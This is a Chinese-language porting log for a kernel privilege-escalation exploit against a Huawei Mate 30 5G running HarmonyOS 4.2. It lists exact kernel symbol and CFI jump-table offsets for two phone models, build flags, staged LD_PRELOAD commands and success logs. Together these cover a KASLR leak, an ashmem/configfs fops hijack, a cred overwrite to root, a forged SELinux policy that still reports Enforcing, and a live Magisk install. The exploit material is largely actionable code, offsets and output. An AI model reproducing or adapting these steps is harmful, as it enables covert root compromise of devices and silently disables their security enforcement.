# TAS-AN00（Mate 30 5G）移植记录

> 目标机：HUAWEI TAS-AN00 / HarmonyOS `4.2.0.136(C00E136R7P4)` / Linux `5.10.43`
> 基址：`0xffffffc010000000`　内核构建：`#1 SMP PREEMPT Tue Sep 16 10:48:12 CST 2025`
> 状态：提权 ✅　Magisk live ✅　Zygisk ❌

## 1. 结论

本移植在 TAS-AN00 上完成了端到端验证：

| 项目 | 结果 | 证据 |
|---|---|---|
| KASLR slide 泄漏 | ✅ | `slide-kaslr-ok source=blocked_reason base=ffffffd52a680000 support=2` |
| 写原语 / configfs 读 | ✅ | `cfi write ret=35`、`cfi read ret=35`、`init_task.comm="swapper/0"` |
| 提权 | ✅ | `hvc3: redirect live`、`root=1`、`exploit completed` |
| su | ✅ | `su -c id` → `uid=0(root)` |
| Magisk live | ✅ | `31.1:MAGISK:R`，magiskd 运行 |
| Zygisk | ❌ | `/debug_ramdisk/.magisk/zygisk` 不存在 |

单轮提权成功率实测约 1/3（失败的典型是 CFI 阶段写没落地，`cfi stage failed step=4`），失败后需重启再试。

## 2. 偏移从哪来

不是猜的，也不是从别的机型借的，而是从本机固件反推：

```
BOOT.img (Android boot v2, page=2048)
  └─ 内核区 gzip 解压 → Image (70 MB, ARM64)
       └─ vmlinux-to-elf → TAS-AN00.elf (206418 个符号)
            └─ 基址 ffffffc010000000（与 KIMAGE_TEXT_BASE 一致）
```

交叉验证（镜像反推 vs 真机实测/既有结果）：

| 符号 | 镜像反推 | 已知真值 |
|---|---|---|
| `init_task` | `0x034947c0` | `0x034947c0` |
| `init_cred` | `0x034a46a8` | 实测 `0x034a46a8` |
| `ashmem_fops` | `0x02ed2bd0` | `0x02ed2bd0` |
| `ashmem_misc+0x10` | `0x03b03108` | `0x03b03108` |
| `hkip_uid_root_bits` | `0x042b0000` | 实测 `0x042b0000` |
| `sysctl_bootid` | `0x03e39d1c` | `0x03e39d1c` |
| `_end` | `0x04300000` | `0x04300000` |

`.cfi_jt` 槽位由镜像跳表逐条扫描得到，与已知值一致：

```
ashmem_ioctl        0x02428650    configfs_read_file       0x02420c7c
compat_ashmem_ioctl 0x02428654    configfs_write_bin_file  0x02421004
ashmem_mmap         0x02422a0c    noop_llseek              0x0241177c
ashmem_open         0x02428ec8    ashmem_llseek            0x024117e4
ashmem_release      0x02428ecc    ashmem_show_fdinfo       0x024127e4
```

## 3. 与 LIO-AL00 的差异

32 项常量需要替换，其余（结构体偏移、`task_struct`/`cred` 布局、`file_operations` 偏移）跨机型通用。

### 3.1 完全一致的项

`init_task`、`root_task_group`、`security_hook_heads`、`kmalloc_caches`、`anon_pipe_buf_ops`（部分）、`mem_section`、`max_pfn`、`memblock`、`memstart_addr`、`task_struct_cachep`、`cred_jar`、`mm_cachep`、`slab_caches`、`core_pattern`、`runqueues`、`__per_cpu_offset`、`__cpu_possible_mask`、`panic_on_warn`、`audit_initialized/enabled`。

### 3.2 需要替换的项

| 项目 | LIO-AL00 | TAS-AN00 | 差 |
|---|---|---|---|
| `P0_PHYS_OFFSET` | `0x40000000` | `0x0` | 模型不同 |
| `P0_KERNEL_PHYS_LOAD` | `0x40200000` | `0x80000` | 模型不同 |
| `INIT_CRED_OFF` | `0x034a46a0` | `0x034a46a8` | +8 |
| `ASHMEM_MISC_OFF` | `0x03b02ab8` | `0x03b030f8` | +0x640 |
| `ASHMEM_FOPS_OFF` | `0x02ed1e10` | `0x02ed2bd0` | +0xdc0 |
| `ANON_PIPE_BUF_OPS_OFF` | `0x02e31bc8` | `0x02e32648` | +0xa80 |
| `SELINUX_STATE_OFF` | `0x03e13ac8` | `0x03e13ae8` | +0x20 |
| `SELINUX_AVC_OFF` | `0x03e12280` | `0x03e122a0` | +0x20 |
| `DATA_DUMP_HI` | `0x042f00f8` | `0x042eff58` | −0x1a0 |
| `SLIDE_RANDOM_BOOT_ID_DATA_OFF` | `0x03e39cdc` | `0x03e39d1c` | +0x40 |
| `SLIDE_SYSCTL_BOOTID_OFF` | `0x03acb878` | `0x03acbeb8` | +0x640 |
| ashmem 各函数（raw） | `0x0110f7xx…` | `0x01115bxx…` | 代码段重排 |
| configfs/splice/llseek | `0x0059xxxx…` | `0x0059xxxx…` | 小幅 |
| 上述函数的 `.cfi_jt` | `0x0242xxxx…` | `0x0242xxxx…` | 小幅 |

### 3.3 slide 锚点

`slide.c` 里两个符号偏移必须按目标机改，否则 `votes=0`：

```c
{"worker_thread",   0x001028b0, 0x960},
{"rcu_gp_kthread",  0x001e2940, 0x1aa8},
```

## 4. 构建

`build_tas.sh` 复刻 `build_all.bat`，用 NDK 28.2 + API 35：

```bash
cd lion-port
bash build_tas.sh
# 产物: build/TAS-AN00/bin/{cve-2026-43499, cve-exp64, hu}
```

关键点：`src/offset.h` 改为可替换的头文件选择，构建时必须带

```
-DTARGET_HEADER_PATH='"targets/TAS-AN00/target.h"'
```

否则会静默编译进 LIO-AL00 的偏移（曾踩过：日志 `label=lio_kirin990_…`、`phys_offset=0x40000000` 就是没生效）。

## 5. 运行

```bash
# 阶段 1：只验证 KASLR（零副作用）
LD_PRELOAD=/data/local/tmp/cve.bin EXP_LOG=1 SLIDE_ONLY=1 /system/bin/true

# 阶段 2：只读诊断（劫持 fops 但不改 cred）
LD_PRELOAD=/data/local/tmp/cve.bin EXP_LOG=1 DIAG_READ=1 /system/bin/true

# 阶段 3：完整提权 + relay
LD_PRELOAD=/data/local/tmp/cve.bin EXP_LOG=1 ROOTSVC=1 SVC_SID=73 \
  SVC_FINAL_INIT=1 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=8 SVC_PERM=1 \
  SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 /system/bin/true
```

随后 `hu sh /data/local/tmp/magisk-adb/setup.sh up` 装 Magisk。

## 6. 踩过的坑

1. **`cve.so` 会被系统清理**：`/data/local/tmp` 下的 `.so` 文件会在若干分钟后消失，改用 `.bin` 扩展名即可（`LD_PRELOAD` 不要求后缀）。但重启后仍可能被清，需重新推送。
2. **boot_id 会被 DIAG 写脏**：`DIAG_READ` 会把 boot_id 缓冲区前 8 字节写成内核指针，之后 ashmem 路径变成 `/dev/ashmem<乱码>` 导致 `open` ENOENT。**每轮之间必须重启**。
3. **不要连续跑**：失败的 CFI 会留下被劫持的 `misc_fops`，工具自身会报 `no retry this boot`，必须重启。
4. **手动重启 zygote 有黑屏风险**：`setup.sh` 的 `[6/7]` 用脚本停/起 zygote，偶发 `systemui` 卡在 D 状态、桌面全黑（负一屏正常）。重启即恢复。
5. **`sys.boot_completed` 未复位（已修）**：旧版脚本在 `[6/7]` 把它置 0 后再没恢复，系统一直认为“还在开机”，直接后果是 `pm install` 报 `INSTALL_FAILED_PACKAGE_CHANGED`、UI 不稳定甚至死机。现在 `[6/7]` 结束与 `EXIT` trap 都会恢复为 1。
6. **`zygisk=1` 从未写入（已修）**：旧版在 `[4/7]` 写，但该步之前 `[1/7]` 已停掉 magiskd，`--sqlite` 没有 socket，静默失败。现在改到 `cmd_up` 开头（daemon 存活时）写入并回读确认。
7. **首次 Zygisk 注入必然失败（时序）**：第三方实现（NeoZygisk 等）在首次注入时 `libandroid_runtime.so` 尚未加载完，`lsplt::CommitHook()` 必然失败并打印 `zygisk64: plt_hook failed`。**在 monitor 就绪后软重启一次 zygote 即可成功**（实测：重启后 `libzygisk` 已映射进 zygote 且不再报错）。已做成 `ZYGOTE_FIX=1` 开关，默认关闭——它会短暂重启框架，偶发黑屏。
8. **内置 Zygisk 在 live 模式下不可用**：`/debug_ramdisk/.magisk/zygisk` 永远不会生成，因为它依赖 magiskinit 在真实 boot 阶段对 zygote 做的注入准备。live 安装必须走第三方实现（NeoZygisk / ReZygisk），且按第 7 条处理时序。
9. **`zygisk_health_check`**：脚本现在会检查 `system_server` 是否存活、`systemui` 是否卡在 D 状态，异常时提示“先重启，别再叠加操作”。

## 7. Kitsune Mask 的额外结论（未采用）

试过用 Kitsune Mask（`io.github.x0eg0.magisk`，v30.7）替换官方管理器，**daemon 可用、su 可用，但管理器会被 magiskd 自动卸载**：

- 现象：安装后 20–25 秒被 `pm uninstall` 删除；停掉 magiskd 则不再删除。
- 代码路径：`native/src/core/package.cpp` 的 `get_manager()` 签名校验，
  `default_cert` 来自 `/data/adb/magisk/magisk.apk`（`preserve_stub_apk()`）。
- live 安装不部署该文件 → 期望证书为空 → 任何管理器都被判为不匹配。
- 补上该文件后仍失败，且无 `cert:` 解析错误，说明该 release 二进制与 tag 源码不一致
  （源码 `ENFORCE_SIGNATURE=0`，二进制内该校验为开启）。
- 静态打补丁受阻：二进制被 strip，字符串表为长度前缀混淆，`pm uninstall` 相关串无直接 xref。

结论：这条路线在 TAS-AN00 上不可用，官方 31.1 反而完整可用（除 Zygisk）。

## 8. 风险

- **临时 root**：内存态改动，重启全失效。
- **伪 permissive**：`hvc3` 把 `selinux_state.policy` 指向伪造 policydb，`getenforce` 仍显示 Enforcing，但整机在 LSM 层实际失防。
- **设备不稳定**：dangling waiter 会累积，长跑后崩溃；手动改 zygote 可能导致黑屏。
- 仅在本机（TAS-AN00 `4.2.0.136(C00E136R7P4)`）验证，其他 build 的 `.data` 偏移不可跨版本借用。
